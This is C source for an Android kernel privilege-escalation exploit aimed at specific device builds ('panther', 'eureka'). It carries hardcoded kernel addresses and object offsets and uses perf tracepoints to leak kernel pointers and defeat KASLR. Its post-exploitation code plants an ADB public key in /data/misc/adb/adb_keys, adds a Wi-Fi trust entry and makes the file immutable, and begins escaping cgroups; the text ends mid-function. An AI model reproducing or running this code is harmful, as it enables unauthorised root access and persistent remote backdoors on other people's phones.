/* Made by dup3r */
#include <arpa/inet.h>
#include <dirent.h>
#include <errno.h>
#include <fcntl.h>
#include <linux/fs.h>
#include <linux/perf_event.h>
#include <netinet/in.h>
#include <pthread.h>
#include <sys/ipc.h>
#include <sys/msg.h>
#include <netinet/tcp.h>
#include <poll.h>
#include <sched.h>
#include <signal.h>
#include <stdarg.h>
#include <stdbool.h>
#include <stddef.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/mount.h>
#include <sys/reboot.h>
#include <sys/resource.h>
#include <sys/socket.h>
#include <sys/stat.h>
#include <sys/system_properties.h>
#include <sys/syscall.h>
#include <sys/types.h>
#include <sys/un.h>
#include <sys/wait.h>
#include <sys/xattr.h>
#include <time.h>
#include <unistd.h>
#include "a.h"
#include "c.h"
#include "d.h"
#ifndef PROP_VALUE_MAX
#define PROP_VALUE_MAX 92
#endif
#define PROFILE_PANTHER_INCREMENTAL "4183210024500610"
#define PROFILE_EUREKA_INCREMENTAL "53145330037100520"
#define PROFILE_PANTHER_CFI_JT 0xffffffc00943ffc0ULL
#define PROFILE_PANTHER_CRED_RET 0xffffffc00820b1d0ULL
#define PROFILE_PANTHER_SELINUX 0xffffffc00a9431d8ULL
#define PROFILE_PANTHER_ZERO_PAGE 0xffffffc00a8ed000ULL
#define PROFILE_EUREKA_CFI_JT 0xffffffc0094400c0ULL
#define PROFILE_EUREKA_CRED_RET 0xffffffc00820b370ULL
#define PROFILE_EUREKA_SELINUX 0xffffffc00a9531d8ULL
#define PROFILE_EUREKA_ZERO_PAGE 0xffffffc00a8fd000ULL
struct device_profile {
 const char *name;
 const char *incremental;
 const char *device;
 uint64_t sock_rmem_free_cfi_jt;
 uint64_t cred_alloc_ret;
 uint64_t selinux_state;
 uint64_t empty_zero_page;
 const unsigned int *kaslr_sites;
 unsigned int kaslr_nr_sites;
};
static const struct device_profile profile_panther = {
 .name = "panther",
 .incremental = PROFILE_PANTHER_INCREMENTAL,
 .device = "panther",
 .sock_rmem_free_cfi_jt = PROFILE_PANTHER_CFI_JT,
 .cred_alloc_ret = PROFILE_PANTHER_CRED_RET,
 .selinux_state = PROFILE_PANTHER_SELINUX,
 .empty_zero_page = PROFILE_PANTHER_ZERO_PAGE,
 .kaslr_sites = kaslr_ret_sites,
 .kaslr_nr_sites = KASLR_NR_SITES,
};
static const struct device_profile profile_eureka = {
 .name = "eureka",
 .incremental = PROFILE_EUREKA_INCREMENTAL,
 .device = "eureka",
 .sock_rmem_free_cfi_jt = PROFILE_EUREKA_CFI_JT,
 .cred_alloc_ret = PROFILE_EUREKA_CRED_RET,
 .selinux_state = PROFILE_EUREKA_SELINUX,
 .empty_zero_page = PROFILE_EUREKA_ZERO_PAGE,
 .kaslr_sites = kaslr_ret_sites_eureka,
 .kaslr_nr_sites = KASLR_NR_SITES_EUREKA,
};
static const struct device_profile *g_profile;
#ifndef IPV6_ADDRFORM
#define IPV6_ADDRFORM 1
#endif
#ifndef IPV6_V6ONLY
#define IPV6_V6ONLY 26
#endif
#define TCPV6_OBJECT_SIZE 0x9c0U
#define TCPV6_STRIDE 0xa00U
#define TCPV6_PINET6_OFF 0x928U
#define IPV6_PINFO_SIZE 0x98U
#define TCPV6_MAX_OBJECTS 12U
#define NP_FL6_OFF 0x68U
#define NP_OPT_OFF 0x70U
#define NP_PKT_OFF 0x78U
#define NP_RXM_OFF 0x80U
#define SKB_SK_OFF 0x18U
#define SKB_DST_OFF 0x58U
#define SKB_DESTRUCTOR_OFF 0x60U
#define SKB_NFCT_OFF 0x68U
#define SKB_FCLONE_OFF 0x7eU
#define SKB_EXT_OFF 0x7fU
#define SKB_HEAD_OFF 0xd0U
#define SKB_TRUESIZE_OFF 0xe0U
#define SKB_USERS_OFF 0xe4U
#define SKB_FCLONE_CLONE 2U
#define SKB_SK_DELTA 0xe8ULL
#define SOCK_RMEM_FREE_CFI_JT (g_profile->sock_rmem_free_cfi_jt)
#define CRED_ALLOC_RET (g_profile->cred_alloc_ret)
#define SELINUX_STATE (g_profile->selinux_state)
#define SELINUX_ENFORCE_PATH "/sys/fs/selinux/enforce"
#define CRED_REQ 0xa8ULL
#define CRED_ALLOC 0xc0ULL
#define KASLR_ALIGN 0x200000ULL
#define KASLR_MIN 0x1000000000ULL
#define KASLR_MAX 0x3000000000ULL
#define PAGE_SZ 0x1000ULL
#define FAKE_OFF 0x200U
#define FAKE_FCLONE_REF (FAKE_OFF + 0xf0U)
#define MAX_SOCKS 3000
#define MAX_PIPES 512
#define PAGES_PER_PIPE 64
#define MAX_PRE_PIPES 512
#define PRE_PAGES_PER_PIPE 8
#define MAX_ATTEMPTS 16
#define MAX_ROTATE_SOCKS 32
#define CHILD_REAP_US 1000
#define EMPTY_ZERO_PAGE (g_profile->empty_zero_page)
#define CHILD_HELLO 0x52445931
#define CHILD_MAGIC 0x50474552
#define CHILD_TAG "credwait"
#define STAGE_CPU 2
static void logmsg(const char *fmt, ...)
{
 va_list ap;
 va_start(ap, fmt);
 vfprintf(stdout, fmt, ap);
 va_end(ap);
 fflush(stdout);
}
static const struct device_profile *profile_for_build(const char *inc,
            const char *fp)
{
 if (inc != NULL && inc[0] != '\0') {
  if (strcmp(inc, PROFILE_PANTHER_INCREMENTAL) == 0)
   return &profile_panther;
  if (strcmp(inc, PROFILE_EUREKA_INCREMENTAL) == 0)
   return &profile_eureka;
 }
 if (fp != NULL && fp[0] != '\0') {
  if (strstr(fp, "/" PROFILE_PANTHER_INCREMENTAL ":") != NULL ||
      strstr(fp, "/" PROFILE_PANTHER_INCREMENTAL "/") != NULL)
   return &profile_panther;
  if (strstr(fp, "/" PROFILE_EUREKA_INCREMENTAL ":") != NULL ||
      strstr(fp, "/" PROFILE_EUREKA_INCREMENTAL "/") != NULL)
   return &profile_eureka;
 }
 return NULL;
}
static bool build_prop_lookup(const char *key, char *out, size_t out_size)
{
 static const char *const paths[] = {
  "/product/build.prop", "/system/build.prop",
  "/vendor/build.prop", "/odm/etc/build.prop",
  "/system_ext/build.prop",
 };
 char buf[16384];
 size_t klen = strlen(key);
 unsigned int p;
 for (p = 0; p < sizeof(paths) / sizeof(paths[0]); p++) {
  int fd = open(paths[p], O_RDONLY | O_CLOEXEC);
  ssize_t got;
  char *line;
  size_t rest;
  if (fd < 0)
   continue;
  got = read(fd, buf, sizeof(buf));
  close(fd);
  if (got <= 0)
   continue;
  line = buf;
  rest = (size_t)got;
  while (rest > 0) {
   char *nl = memchr(line, '\n', rest);
   size_t len = nl ? (size_t)(nl - line) : rest;
   if (len > klen && memcmp(line, key, klen) == 0 &&
       line[klen] == '=') {
    size_t vlen = len - klen - 1;
    const char *v = line + klen + 1;
    if (vlen >= out_size)
     vlen = out_size - 1;
    memcpy(out, v, vlen);
    out[vlen] = '\0';
    return true;
   }
   if (!nl)
    break;
   line = nl + 1;
   rest -= len + 1;
  }
 }
 return false;
}
static bool getprop_read(const char *key, char *out, size_t out_size)
{
 int fds[2];
 pid_t p;
 if (out_size == 0)
  return false;
 if (pipe(fds) != 0)
  return false;
 p = fork();
 if (p < 0) {
  close(fds[0]);
  close(fds[1]);
  return false;
 }
 if (p == 0) {
  close(fds[0]);
  if (dup2(fds[1], STDOUT_FILENO) < 0)
   _exit(127);
  close(fds[1]);
  execl("/system/bin/getprop", "getprop", key, (char *)NULL);
  _exit(127);
 }
 close(fds[1]);
 {
  ssize_t n = read(fds[0], out, out_size - 1);
  int st;
  close(fds[0]);
  (void)waitpid(p, &st, 0);
  if (n <= 0)
   return false;
  out[n] = '\0';
  while (n > 0 && (out[n - 1] == '\n' || out[n - 1] == '\r'))
   out[--n] = '\0';
  return out[0] != '\0';
 }
}
static const struct device_profile *select_device_profile(void)
{
 char inc[PROP_VALUE_MAX] = { 0 };
 char fp[PROP_VALUE_MAX] = { 0 };
 char dev[PROP_VALUE_MAX] = { 0 };
 const struct device_profile *profile;
 if (__system_property_get("ro.build.version.incremental", inc) <= 0)
  inc[0] = '\0';
 if (__system_property_get("ro.build.fingerprint", fp) <= 0 ||
     strncmp(fp, "Must use __system_property_read_callback",
      40) == 0)
  fp[0] = '\0';
 if (__system_property_get("ro.product.device", dev) <= 0)
  dev[0] = '\0';
 if (inc[0] == '\0') {
  if (build_prop_lookup("ro.build.version.incremental", inc,
          sizeof(inc)))
   logmsg("[*] incremental read from build.prop fallback\n");
 }
 if (fp[0] == '\0')
  (void)build_prop_lookup("ro.build.fingerprint", fp,
     sizeof(fp));
 if (dev[0] == '\0')
  (void)build_prop_lookup("ro.product.device", dev,
     sizeof(dev));
 if (inc[0] == '\0' &&
     getprop_read("ro.build.version.incremental", inc,
      sizeof(inc)))
  logmsg("[*] incremental read via getprop\n");
 if (fp[0] == '\0')
  (void)getprop_read("ro.build.fingerprint", fp, sizeof(fp));
 if (dev[0] == '\0')
  (void)getprop_read("ro.product.device", dev, sizeof(dev));
 logmsg("[*] build: incremental=%s device=%s fingerprint=%s\n",
      inc[0] ? inc : "(none)", dev[0] ? dev : "(none)",
      fp[0] ? fp : "(none)");
 profile = profile_for_build(inc, fp);
 if (profile == NULL) {
  logmsg("[-] unsupported build: no hardcoded profile for "
       "incremental '%s'\n", inc[0] ? inc : "(none)");
  logmsg("[-] supported increments: %s (panther), %s (eureka)\n",
       PROFILE_PANTHER_INCREMENTAL, PROFILE_EUREKA_INCREMENTAL);
  return NULL;
 }
 if (dev[0] != '\0' && strcmp(dev, profile->device) != 0)
  logmsg("[!] product device '%s' differs from profile '%s'; "
       "trusting build incremental\n", dev, profile->device);
 return profile;
}
static void pin_cpu(int cpu)
{
 cpu_set_t set;
 CPU_ZERO(&set);
 CPU_SET(cpu, &set);
 if (sched_setaffinity(0, sizeof(set), &set) != 0)
  logmsg("[!] sched_setaffinity(%d): %s\n", cpu, strerror(errno));
}
static uint32_t ld32(const unsigned char *p)
{
 uint32_t v;
 memcpy(&v, p, sizeof(v));
 return v;
}
static uint64_t ld64(const unsigned char *p)
{
 uint64_t v;
 memcpy(&v, p, sizeof(v));
 return v;
}
static void st32(unsigned char *p, uint32_t v)
{
 memcpy(p, &v, sizeof(v));
}
static void st64(unsigned char *p, uint64_t v)
{
 memcpy(p, &v, sizeof(v));
}
#define PERF_RING_PAGES 64U
struct kmem_ev {
 uint64_t tstamp;
 uint64_t site;
 uint64_t ptr;
 uint64_t req;
 uint64_t alloc;
 int32_t pid;
};
struct perf_ring {
 int fd;
 void *base;
 size_t map_sz;
};
static unsigned g_kmem_alloc_id;
static unsigned g_kmalloc_id;
static uint16_t ld16(const unsigned char *p)
{
 uint16_t v;
 memcpy(&v, p, sizeof(v));
 return v;
}
static bool kernel_ptr(uint64_t p)
{
 return p >= 0xffffff8000000000ULL;
}
static int perf_open_event(struct perf_event_attr *attr, pid_t pid)
{
 return (int)syscall(SYS_perf_event_open, attr, pid, -1, -1, 0);
}
static int perf_ring_open(struct perf_ring *r, uint32_t id, pid_t pid)
{
 struct perf_event_attr attr;
 memset(r, 0, sizeof(*r));
 r->fd = -1;
 memset(&attr, 0, sizeof(attr));
 attr.type = PERF_TYPE_TRACEPOINT;
 attr.size = PERF_ATTR_SIZE_VER0;
 attr.config = id;
 attr.sample_period = 1;
 attr.sample_type = PERF_SAMPLE_RAW;
 attr.wakeup_events = 1;
 attr.disabled = 1;
 r->fd = perf_open_event(&attr, pid);
 if (r->fd < 0)
  return -1;
 r->map_sz = PAGE_SZ * (PERF_RING_PAGES + 1);
 r->base = mmap(NULL, r->map_sz, PROT_READ | PROT_WRITE, MAP_SHARED,
         r->fd, 0);
 if (r->base == MAP_FAILED) {
  r->base = NULL;
  close(r->fd);
  r->fd = -1;
  return -1;
 }
 return 0;
}
static void perf_ring_close(struct perf_ring *r)
{
 if (r->base)
  munmap(r->base, r->map_sz);
 if (r->fd >= 0)
  close(r->fd);
 r->base = NULL;
 r->fd = -1;
 r->map_sz = 0;
}
static void ring_copy(unsigned char *dst, const unsigned char *ring,
        size_t sz, uint64_t pos, size_t n)
{
 size_t off = (size_t)(pos & (sz - 1));
 size_t first = sz - off;
 if (first >= n) {
  memcpy(dst, ring + off, n);
  return;
 }
 memcpy(dst, ring + off, first);
 memcpy(dst + first, ring, n - first);
}
static int perf_collect(struct perf_ring *r, uint32_t id, struct kmem_ev *out,
   int max)
{
 struct perf_event_mmap_page *meta = r->base;
 size_t doff = meta->data_offset ? (size_t)meta->data_offset : PAGE_SZ;
 size_t dsz = meta->data_size ? (size_t)meta->data_size :
           r->map_sz - doff;
 unsigned char *ring;
 uint64_t head, tail;
 int cnt = 0;
 (void)id;
 if (doff >= r->map_sz)
  doff = PAGE_SZ;
 if (dsz == 0 || dsz > r->map_sz - doff || (dsz & (dsz - 1)) != 0)
  dsz = r->map_sz - doff;
 ring = (unsigned char *)r->base + doff;
 head = __atomic_load_n(&meta->data_head, __ATOMIC_ACQUIRE);
 tail = meta->data_tail;
 while (tail + 8 <= head && cnt < max) {
  unsigned char hdr[8];
  uint32_t type, hsize;
  ring_copy(hdr, ring, dsz, tail, 8);
  type = ld32(hdr);
  hsize = (uint32_t)ld16(hdr + 6);
  if (hsize < 8 || hsize > (1U << 20))
   break;
  if (type == PERF_RECORD_SAMPLE && hsize >= 12) {
   unsigned char rec[12];
   ring_copy(rec, ring, dsz, tail, 12);
   {
    uint32_t raw = ld32(rec + 8);
    if (raw >= 48 && raw <= 4096 &&
        hsize >= 12U + raw) {
     unsigned char buf[4096];
     ring_copy(buf, ring, dsz, tail + 12, raw);
     {
      struct kmem_ev *e = &out[cnt];
      e->tstamp = 0;
      e->pid = -1;
      e->site = ld64(buf + 8);
      e->ptr = ld64(buf + 16);
      e->req = ld64(buf + 24);
      e->alloc = ld64(buf + 32);
      cnt++;
     }
    }
   }
  }
  tail += hsize;
 }
 __atomic_store_n(&meta->data_tail, tail, __ATOMIC_RELEASE);
 return cnt;
}
static void perf_enable(struct perf_ring *r, int on)
{
 (void)ioctl(r->fd, on ? PERF_EVENT_IOC_ENABLE : PERF_EVENT_IOC_DISABLE,
      0);
}
static void perf_set_filter(struct perf_ring *r, const char *filter)
{
 if (filter)
  (void)ioctl(r->fd, PERF_EVENT_IOC_SET_FILTER, filter);
}
static int perf_field_exists(uint32_t id, const char *filter)
{
 struct perf_event_attr attr;
 int fd;
 memset(&attr, 0, sizeof(attr));
 attr.type = PERF_TYPE_TRACEPOINT;
 attr.size = PERF_ATTR_SIZE_VER0;
 attr.config = id;
 attr.disabled = 1;
 fd = perf_open_event(&attr, getpid());
 if (fd < 0)
  return 0;
 if (ioctl(fd, PERF_EVENT_IOC_SET_FILTER, filter) != 0) {
  close(fd);
  return 0;
 }
 close(fd);
 return 1;
}
static int perf_try_id(uint32_t id, struct kmem_ev *evs, int max)
{
 struct perf_ring r;
 int c, i, hit = 0;
 if (!perf_field_exists(id, "bytes_req == 2496"))
  return 0;
 if (perf_ring_open(&r, id, getpid()) != 0)
  return 0;
 perf_set_filter(&r, "bytes_req == 2496");
 (void)ioctl(r.fd, PERF_EVENT_IOC_RESET, 0);
 perf_enable(&r, 1);
 {
  int fd = socket(AF_INET6, SOCK_STREAM | SOCK_CLOEXEC, 0);
  if (fd >= 0)
   close(fd);
 }
 perf_enable(&r, 0);
 c = perf_collect(&r, id, evs, max);
 for (i = 0; i < c; i++) {
  if (evs[i].req == TCPV6_OBJECT_SIZE &&
      evs[i].alloc == TCPV6_STRIDE && kernel_ptr(evs[i].ptr) &&
      kernel_ptr(evs[i].site)) {
   hit = 1;
   break;
  }
 }
 perf_ring_close(&r);
 return hit;
}
static unsigned read_tracefs_tp_id(const char *event);
static int perf_discover_kmem(void)
{
 struct kmem_ev evs[64];
 uint32_t id;
 if (g_kmem_alloc_id)
  return 0;
 id = read_tracefs_tp_id("kmem_cache_alloc");
 if (id != 0 && perf_try_id(id, evs, 64)) {
  g_kmem_alloc_id = id;
  logmsg("[+] kmem_cache_alloc tracepoint id=%u (perf raw)\n", id);
  return 0;
 }
 for (id = 1; id < 20000; id++) {
  if (!perf_try_id(id, evs, 64))
   continue;
  g_kmem_alloc_id = id;
  logmsg("[+] kmem_cache_alloc tracepoint id=%u (perf raw)\n", id);
  return 0;
 }
 logmsg("[-] kmem_cache_alloc tracepoint not found via perf\n");
 return -1;
}
static unsigned read_tracefs_tp_id(const char *event)
{
 const char *paths[2] = {
  "/sys/kernel/tracing/events/kmem/%s/id",
  "/sys/kernel/debug/tracing/events/kmem/%s/id"
 };
 int i;
 for (i = 0; i < 2; i++) {
  char path[256], buf[32];
  int fd;
  ssize_t n;
  snprintf(path, sizeof(path), paths[i], event);
  fd = open(path, O_RDONLY | O_CLOEXEC);
  if (fd < 0)
   continue;
  n = read(fd, buf, sizeof(buf) - 1);
  close(fd);
  if (n <= 0)
   continue;
  buf[n] = '\0';
  if (buf[0] >= '0' && buf[0] <= '9')
   return (unsigned)atoi(buf);
 }
 return 0;
}
static int perf_validate_kmalloc_id(uint32_t id)
{
 struct perf_ring r;
 struct kmem_ev evs[64];
 unsigned char buf[RM_TEXT_8K];
 int sv[2], c, i, hit = 0, sndbuf = 4 << 20;
 if (!perf_field_exists(id, "bytes_req == 8192"))
  return 0;
 if (socketpair(AF_UNIX, SOCK_DGRAM | SOCK_CLOEXEC, 0, sv) != 0)
  return 0;
 (void)setsockopt(sv[0], SOL_SOCKET, SO_RCVBUF, &sndbuf,
    sizeof(sndbuf));
 (void)setsockopt(sv[1], SOL_SOCKET, SO_SNDBUF, &sndbuf,
    sizeof(sndbuf));
 if (perf_ring_open(&r, id, getpid()) != 0) {
  close(sv[0]);
  close(sv[1]);
  return 0;
 }
 perf_set_filter(&r, "bytes_req == 8192");
 (void)ioctl(r.fd, PERF_EVENT_IOC_RESET, 0);
 perf_enable(&r, 1);
 memset(buf, 0x5a, sizeof(buf));
 (void)send(sv[1], buf, RM_TEXT_8K, MSG_DONTWAIT);
 perf_enable(&r, 0);
 c = perf_collect(&r, id, evs, 64);
 for (i = 0; i < c; i++) {
  if (evs[i].req == 8192 && evs[i].alloc == 8192 &&
      kernel_ptr(evs[i].ptr) && kernel_ptr(evs[i].site)) {
   hit = 1;
   break;
  }
 }
 perf_ring_close(&r);
 close(sv[0]);
 close(sv[1]);
 return hit;
}
static int perf_discover_kmalloc(void)
{
 uint32_t id;
 if (g_kmalloc_id)
  return 0;
 id = read_tracefs_tp_id("kmalloc");
 if (id != 0 && perf_validate_kmalloc_id(id)) {
  g_kmalloc_id = id;
  logmsg("[+] kmalloc tracepoint id=%u (capture verify)\n", id);
  return 0;
 }
 for (id = 1; id < 20000; id++) {
  if (!perf_validate_kmalloc_id(id))
   continue;
  g_kmalloc_id = id;
  logmsg("[+] kmalloc tracepoint id=%u (capture verify)\n", id);
  return 0;
 }
 logmsg("[-] kmalloc 8k tracepoint not found via perf\n");
 return -1;
}
static bool g_slide_ok;
static uint64_t g_slide;
static bool set_slide_from_site(uint64_t site)
{
 uint64_t slide;
 if ((site >> 48) != 0xffffULL || site < CRED_ALLOC_RET)
  return false;
 if ((site & (KASLR_ALIGN - 1)) != (CRED_ALLOC_RET & (KASLR_ALIGN - 1)))
  return false;
 slide = site - CRED_ALLOC_RET;
 if (slide != 0 && (slide < KASLR_MIN || slide >= KASLR_MAX))
  return false;
 if ((slide & (KASLR_ALIGN - 1)) != 0)
  return false;
 if (g_slide_ok && slide != g_slide) {
  logmsg("[-] cred site slide %#llx disagrees with oracle %#llx\n",
       (unsigned long long)slide,
       (unsigned long long)g_slide);
  return false;
 }
 g_slide = slide;
 g_slide_ok = true;
 return true;
}
static int read_selinux_enforce(void)
{
 char byte;
 int fd = open(SELINUX_ENFORCE_PATH, O_RDONLY | O_CLOEXEC);
 if (fd < 0)
  return -1;
 if (read(fd, &byte, 1) != 1) {
  close(fd);
  return -1;
 }
 close(fd);
 return byte == '0' ? 0 : (byte == '1' ? 1 : -1);
}
struct cred_report {
 int32_t magic;
 int32_t uid;
 int32_t euid;
 int32_t setuid_ret;
 int32_t setuid_errno;
 int32_t ruid;
 int32_t reuid;
 int32_t rsuid;
 int32_t proc_uid_ok;
 uint32_t proc_uid;
 int32_t enforce;
 int32_t caps_ok;
 uint64_t self_cred;
 uint64_t cap_inh;
 uint64_t cap_prm;
 uint64_t cap_eff;
 uint64_t cap_bnd;
 uint64_t cap_amb;
};
#define CRED_CAP_INH_OFF 0x28U
#define CRED_CAP_PRM_OFF 0x30U
#define CRED_CAP_EFF_OFF 0x38U
#define CRED_CAP_BND_OFF 0x40U
#define CRED_CAP_AMB_OFF 0x48U
#define CAP_FULL_LO 0xffffffffU
#define CAP_FULL_HI 0x1ffU
static pid_t g_helper_pid = -1;
static int g_helper_go = -1;
static int g_helper_st = -1;
static int leak_cred_two_pass(uint64_t *out);
static bool read_proc_uid(pid_t pid, uint32_t *uid_out);
static bool read_proc_caps(uint64_t *inh, uint64_t *prm, uint64_t *eff,
      uint64_t *bnd, uint64_t *amb);
static uint64_t leak_cred_after_setuid(uid_t uid, int *ret_out,
           int *err_out);
static int set_selinux_label(const char *path, const char *ctx)
{
 return setxattr(path, "security.selinux", ctx, strlen(ctx) + 1, 0);
}
static int get_selinux_label(const char *path, char *ctx, size_t len)
{
 ssize_t n = getxattr(path, "security.selinux", ctx, len - 1);
 if (n <= 0) {
  ctx[0] = '\0';
  return -1;
 }
 ctx[n] = '\0';
 return 0;
}
static int write_full_fd(int fd, const void *buf, size_t len)
{
 const char *p = (const char *)buf;
 while (len > 0) {
  ssize_t n = write(fd, p, len);
  if (n < 0) {
   if (errno == EINTR)
    continue;
   return -1;
  }
  if (n == 0)
   return -1;
  p += n;
  len -= (size_t)n;
 }
 return 0;
}
static char *read_whole_file(const char *path, size_t *len_out, size_t maxlen)
{
 int fd = open(path, O_RDONLY | O_CLOEXEC);
 struct stat st;
 char *buf;
 size_t len = 0;
 if (fd < 0)
  return NULL;
 if (fstat(fd, &st) != 0 || st.st_size < 0 ||
     (size_t)st.st_size > maxlen) {
  close(fd);
  return NULL;
 }
 buf = malloc((size_t)st.st_size + 1);
 if (buf == NULL) {
  close(fd);
  return NULL;
 }
 while (len < (size_t)st.st_size) {
  ssize_t n = read(fd, buf + len, (size_t)st.st_size - len);
  if (n <= 0) {
   if (n < 0 && errno == EINTR)
    continue;
   break;
  }
  len += (size_t)n;
 }
 close(fd);
 buf[len] = '\0';
 if (len_out != NULL)
  *len_out = len;
 return buf;
}
static int get_wifi_bssid(char *out, size_t outlen)
{
 FILE *f = popen("/system/bin/cmd wifi status 2>/dev/null", "r");
 char line[1024];
 int found = 0;
 if (f == NULL)
  return -1;
 while (fgets(line, sizeof(line), f) != NULL) {
  char *p = strstr(line, "BSSID: ");
  char *q;
  int i;
  if (p == NULL)
   continue;
  p += 7;
  if (strlen(p) < 17)
   continue;
  for (i = 0; i < 17; i++) {
   char c = p[i];
   if (i % 3 == 2) {
    if (c != ':')
     break;
   } else if (!((c >= '0' && c <= '9') ||
         (c >= 'a' && c <= 'f') ||
         (c >= 'A' && c <= 'F'))) {
    break;
   }
  }
  if (i != 17)
   continue;
  q = p + 17;
  if (*q != '\0' && *q != ',' && *q != ' ' && *q != '\n' &&
      *q != '\r')
   continue;
  if ((size_t)17 + 1 > outlen)
   break;
  memcpy(out, p, 17);
  out[17] = '\0';
  found = 0;
  for (i = 0; i < 17; i++) {
   if (out[i] >= 'A' && out[i] <= 'F')
    out[i] = (char)(out[i] - 'A' + 'a');
  }
  found = 1;
  break;
 }
 pclose(f);
 return found ? 0 : -1;
}
static int ensure_adb_keys_tiramisu(void)
{
 const char *keys_path = "/data/misc/adb/adb_keys";
 const char *pub_path =
  "/data/user/0/tir.am.isu/files/adbhome/.android/adbkey.pub";
 char *keys, *pub;
 size_t klen = 0, plen = 0;
 int fd;
 struct stat st;
 pub = read_whole_file(pub_path, &plen, 8192);
 if (pub == NULL || plen == 0) {
  free(pub);
  return 0;
 }
 while (plen > 0 && (pub[plen - 1] == '\n' || pub[plen - 1] == '\r'))
  pub[--plen] = '\0';
 if (plen == 0) {
  free(pub);
  return 0;
 }
 keys = read_whole_file(keys_path, &klen, 65536);
 if (keys != NULL && strstr(keys, pub) != NULL) {
  free(keys);
  free(pub);
  return 0;
 }
 fd = open(keys_path, O_WRONLY | O_APPEND | O_CLOEXEC);
 if (fd < 0) {
  free(keys);
  free(pub);
  return -1;
 }
 if (klen > 0 && keys != NULL && keys[klen - 1] != '\n')
  (void)write_full_fd(fd, "\n", 1);
 (void)write_full_fd(fd, pub, plen);
 (void)write_full_fd(fd, "\n", 1);
 close(fd);
 (void)stat(keys_path, &st);
 free(keys);
 free(pub);
 return 0;
}
static int set_immutable_flag(const char *path, bool on)
{
 int fd = open(path, O_RDONLY | O_CLOEXEC);
 int flags = 0;
 int rc;
 if (fd < 0)
  return -1;
 if (ioctl(fd, FS_IOC_GETFLAGS, &flags) != 0) {
  close(fd);
  return -1;
 }
 if (on)
  flags |= FS_IMMUTABLE_FL;
 else
  flags &= ~FS_IMMUTABLE_FL;
 rc = ioctl(fd, FS_IOC_SETFLAGS, &flags);
 close(fd);
 return rc;
}
static int ensure_wifi_trust(void)
{
 const char *path = "/data/misc/adb/adb_temp_keys.xml";
 char *orig = NULL, *compact = NULL, *nw = NULL;
 size_t olen = 0, clen = 0, i, o = 0;
 char bssid[32] = "";
 char needle[96];
 struct stat st;
 char label[256];
 bool have_label = false;
 int rc = -1;
 orig = read_whole_file(path, &olen, 262144);
 if (orig == NULL) {
  logmsg("[!] wifi-trust: cannot read %s: %s\n", path,
       strerror(errno));
  return -1;
 }
 compact = malloc(olen + 1);
 if (compact == NULL) {
  free(orig);
  return -1;
 }
 for (i = 0; i < olen; i++) {
  char c = orig[i];
  if (c == '\r')
   continue;
  if (c == '\n') {
   while (i + 1 < olen &&
          (orig[i + 1] == ' ' || orig[i + 1] == '\t'))
    i++;
   continue;
  }
  compact[o++] = c;
 }
 compact[o] = '\0';
 clen = o;
 if (get_wifi_bssid(bssid, sizeof(bssid)) == 0) {
  snprintf(needle, sizeof(needle),
    "<wifiAP bssid=\"%s\"", bssid);
  if (strstr(compact, needle) == NULL) {
   const char *close = strstr(compact, "</keyStore>");
   char tag[96];
   size_t tlen, pos;
   if (close != NULL) {
    snprintf(tag, sizeof(tag),
      "<wifiAP bssid=\"%s\" />", bssid);
    tlen = strlen(tag);
    pos = (size_t)(close - compact);
    nw = malloc(clen + tlen + 1);
    if (nw != NULL) {
     memcpy(nw, compact, pos);
     memcpy(nw + pos, tag, tlen);
     memcpy(nw + pos + tlen, compact + pos,
            clen - pos + 1);
     free(compact);
     compact = nw;
     clen += tlen;
     nw = NULL;
    }
   }
  }
 }
 if (stat(path, &st) == 0) {
  if (get_selinux_label(path, label, sizeof(label)) == 0)
   have_label = true;
 } else {
  memset(&st, 0, sizeof(st));
  st.st_uid = 1000;
  st.st_gid = 2000;
  st.st_mode = 0600;
 }
 if (clen != olen || memcmp(compact, orig, olen) != 0) {
  char tmp[256];
  int fd;
  snprintf(tmp, sizeof(tmp), "%s.tms.tmp", path);
  unlink(tmp);
  fd = open(tmp, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC,
     0600);
  if (fd >= 0) {
   int wr = write_full_fd(fd, compact, clen);
   if (fchown(fd, st.st_uid, st.st_gid) != 0) {
   }
   (void)fchmod(fd, st.st_mode & 07777);
   close(fd);
   if (wr == 0) {
    if (have_label)
     (void)set_selinux_label(tmp, label);
    if (have_label)
     (void)set_immutable_flag(path, false);
    else
     (void)set_immutable_flag(path, false);
    if (rename(tmp, path) == 0) {
     rc = 0;
     logmsg("[ok] wifi-trust: compacted "
          "%zu -> %zu B bssid=%s\n", olen,
          clen, bssid[0] ? bssid : "?");
    } else {
     logmsg("[!] wifi-trust: rename: %s\n",
          strerror(errno));
     unlink(tmp);
    }
   } else {
    logmsg("[!] wifi-trust: write failed: %s\n",
         strerror(errno));
    unlink(tmp);
   }
  } else {
   logmsg("[!] wifi-trust: temp open failed: %s\n",
        strerror(errno));
  }
 } else {
  rc = 0;
  logmsg("[*] wifi-trust: already compact (%zu B bssid=%s)\n",
       clen, bssid[0] ? bssid : "?");
 }
 (void)set_immutable_flag(path, true);
 (void)ensure_adb_keys_tiramisu();
 free(orig);
 free(compact);
 return rc;
}
static int cgroup_write_pid(const char *path, pid_t pid)
{
 int fd = open(path, O_WRONLY | O_CLOEXEC);
 char b[32];
 int n, ok;
 if (fd < 0)
  return -1;
 n = snprintf(b, sizeof(b), "%d\n", (int)pid);
 ok = write_full_fd(fd, b, (size_t)n) == 0 ? 0 : -1;
 close(fd);
 return ok;
}
static void escape_adbd_cgroup(void)
{
 static const char *const paths[] = {
  "/sys/fs/cgroup/uid_0/cgroup.procs",
  "/sys/fs/cgroup/uid_1000/cgroup.procs",
  "/sys/fs/cgroup/uid_2000/cgroup.procs",
  "/sys/fs/cgroup/cgroup.procs",
  "/sys/fs/cgroup/system/cgroup.procs",
  "/sys/fs/cgroup/system.slice/cgroup.procs",
  "/dev/cpuset/uid_0/cgroup.procs",
  "/dev/cpuset/cgroup.procs",
  "/dev/cpuctl/uid_0/cgroup.procs",
  "/dev/cpuctl/cgroup.procs",
  "/dev/stune/uid_0/cgroup.procs",
  "/dev/stune/cgroup.procs",
  "/dev/blkio/uid_0/cgroup.procs",
  "/dev/blkio/cgroup.procs",
  "/acct/uid_0/cgroup.procs",
  "/acct/cgroup.procs",
  "/sys/fs/cgroup/memory/uid_0/cgroup.procs",
  "/sys/fs/cgroup/memory/cgroup.procs",
  NULL
 };
 char self[256] = "?";
 int i, moved = 0;
 if (readlink("/proc/self/cgroup", self, sizeof(self) - 1) < 0)
  self[0] = '?';
